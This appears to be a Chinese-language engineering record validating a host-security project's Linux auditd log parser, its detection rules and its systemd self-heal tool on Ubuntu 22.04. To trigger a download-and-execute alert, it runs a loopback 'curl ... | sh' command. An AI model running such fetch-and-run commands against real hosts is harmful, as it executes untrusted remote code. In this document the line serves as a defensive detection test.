# Linux 真实验证记录（Ubuntu 22.04.5）

> 2026-11-07 在阿里云 ECS（Ubuntu 22.04.5 LTS / kernel 5.15.0-164 / auditd 3.0.7 / Python 3.10.12）上完成。
> 目的：证明 `adapters/linux/` 不是"只在 Windows 上对着假样例跑通"，而是**能解析真实 auditd 日志并命中规则**。

## 1. 验证步骤（可复现）

```bash
# 1) 安装 auditd（此前未装）
sudo apt-get update -qq && sudo apt-get install -y auditd

# 2) 加临时规则（只采集 execve，带 key 便于筛选）
sudo auditctl -a always,exit -F arch=b64 -S execve -k aegis_exec

# 3) 触发一条"下载执行"型命令（用回环地址 + 1 秒超时，避免外网卡住）
bash -c 'curl -s --connect-timeout 1 --max-time 1 http://127.0.0.1/x.sh | sh'

# 4) 导出真实样例（关键：非交互式 shell 必须加 -if，否则 ausearch 读 stdin 返回 0 行）
sudo ausearch -if /var/log/audit/audit.log -ts recent -k aegis_exec > /tmp/aegis-audit-sample.log

# 5) 用本项目的 LinuxAdapter 解析并跑 core 规则
cd /tmp/aegis && python3 -c "
from adapters.linux import LinuxAdapter
from core import rules
evs = LinuxAdapter().collect('/tmp/aegis-audit-sample.log')
print('事件', len(evs), '告警', len(rules.evaluate_all(evs)))
"
```

## 2. 实测结果

| 项 | 结果 |
| :--- | :--- |
| auditd 状态 | active（enabled 1） |
| 样例行数 | **4,359 行**（SYSCALL 494 / EXECVE 416） |
| 解析事件数 | **494** |
| 事件类型分布 | `process_create: 484` · `network_connect: 10` |
| 命中告警数 | **16 条，全部 R3（下载并执行）** |
| 触发验证明细 | 我们手动执行的 `curl -s --connect-timeout 1 --max-time 1 http://127.0.0.1/x.sh` 被解析出完整命令行并命中 **R3** |
| Linux 上整套 Python 测试 | `Ran 158 tests … OK (skipped=12)`（12 项为 Windows 专属的 `web/console.py` 测试，按平台跳过） |
| 清理 | 临时审计规则已 `auditctl -D` 清空；auditd 保留运行 |

## 3. 真实环境暴露的两个问题（已修复）

| 问题 | 现象 | 修复 |
| :--- | :--- | :--- |
| **数字 syscall 未映射** | 真实 audit.log 里是 `syscall=59`，适配器只认 `execve` → **494 条事件全被判为 `other`**，0 告警 | 新增 `_NUMERIC_SYSCALL` 映射（59/322 execve、42 connect、43/288 accept、44/46/307 send、49 bind、101 ptrace 等），并加 3 项回归测试 |
| **`ausearch` 非交互式读 stdin** | `ausearch -k aegis_exec` 在 SSH 会话里返回 0 行 | 文档改为 `ausearch -if /var/log/audit/audit.log …`；并记录 `EXECVE` 记录不带 `key`，不能用 grep 抽行 |

## 4. 真实样例的回归 fixture

`tests/fixtures/linux-audit-sample.log` 保存了我们触发的那条事件（7 行：SYSCALL / EXECVE / CWD / PATH），
用于离线回归——保证"数字 syscall 会解析成 process_create 并命中 R3"这件事不会退化。

## 5. 边界（不要过度解读）

- 验证的是**采集 → 解析 → 规则命中**这条链路；**未验证**：真实攻击场景、auditd 规则长期运行的性能、`journalctl` 回退、IPv6 saddr。
- 动作层仍为**干跑**（只生成 `systemctl` 命令，不执行）——Linux 侧自愈属 P1 剩余工作。
- auditd 可被 root 停用/清日志；本项目不承诺对抗 root 级对手。

---

# A-2 追加验证：systemd 自愈 + journalctl 回退（2026-11-07）

## 验证方式（不碰服务器现有关键服务）

自建一个临时 unit 作为"被测服务"：

```ini
# /etc/systemd/system/aegis-demo.service
[Service]
Type=simple
ExecStart=/bin/sleep 300
Restart=no
```

1. `systemctl start aegis-demo.service` → active
2. `systemctl stop aegis-demo.service` → inactive（模拟服务挂掉）
3. **干跑**：`python3 -m core.cli heal --unit aegis-demo.service --json` → 只输出命令，**状态仍 inactive**
4. **真执行**：`python3 -m core.cli heal --unit aegis-demo.service --execute --confirm EXECUTE --json`
5. 验证 `systemctl is-active` → **active**
6. 清理：停服务、删 unit、`daemon-reload`、清审计规则

## 实测结果

| 项 | 结果 |
| :--- | :--- |
| 干跑 | `executed=false`，`commands=["systemctl restart aegis-demo.service"]`，**状态未变（inactive）** |
| 真执行 | `executed=true`，`ok=true`，`before=inactive` → `after=active`，退出码 0 |
| 安全门槛 | 无 `--confirm EXECUTE` 时**拒绝执行**（单测覆盖） |
| unit 校验 | 非法字符 / 系统关键单元 / `systemd-*` 前缀一律拒绝 |
| journalctl 回退 | 无文件参数时自动回退：**解析出 1000 条事件（-o export 重建，默认上限；见下方修复说明）**，`last_error` 为空 |
| Linux 上整套测试 | `Ran 186 tests … OK (skipped=12)` |

## 自愈的安全设计（为什么敢真跑）

| 约束 | 实现 |
| :--- | :--- |
| 默认干跑 | `dry_run=True` 是默认值 |
| 双重确认 | 真执行需要 `--execute` **且** `--confirm EXECUTE` |
| unit 白名单 | 正则 `^[A-Za-z0-9][A-Za-z0-9._@:-]{0,63}$`；拒绝 `ssh/dbus/systemd-*` 等 |
| 无 shell | 参数数组 + `shell=False` + 超时（10s） |
| 可回执 | 每次返回结构化 `HealResult`（unit/before/after/commands/ok），可写进 AI-CAP |

### journalctl 回退修复（2026-11-07，真机实测）

**旧实现是坏的**：`journalctl -t audit` 默认 short 格式带 `Nov 07 11:00:00 host audit: ` 前缀，
`auditd.parse_line()` 的行首正则（要求 `type=` / `msg=audit(...)`）全部匹配失败 → **回退解析 0 条**。
（早先文档里"1,365 条"来自 audit.log/ausearch 路径，不是 journalctl。）

**修复**：改用 `journalctl -o export -t audit` 的结构化字段重建 auditd 原始行：

```
_AUDIT_TYPE_NAME=SYSCALL / _AUDIT_ID / __REALTIME_TIMESTAMP / MESSAGE
  → type=SYSCALL msg=audit(<秒>.<微秒>:<id>): <body>
```

**真机验证**（Ubuntu 22.04，journald 中 50 条 audit 记录）：

| 项 | 结果 |
| :--- | :--- |
| 重建行数 | 40 行（`-n 40`） |
| 强制走 journalctl 回退（log_path 指向不存在文件） | **1000 事件**（默认上限）/ `other 733` + `process_create 267` |
| 规则命中 | **12 条 R3**（回环 curl 等） |
| 对照 audit.log/ausearch | 4334 事件（同一时间窗，日志全量） |
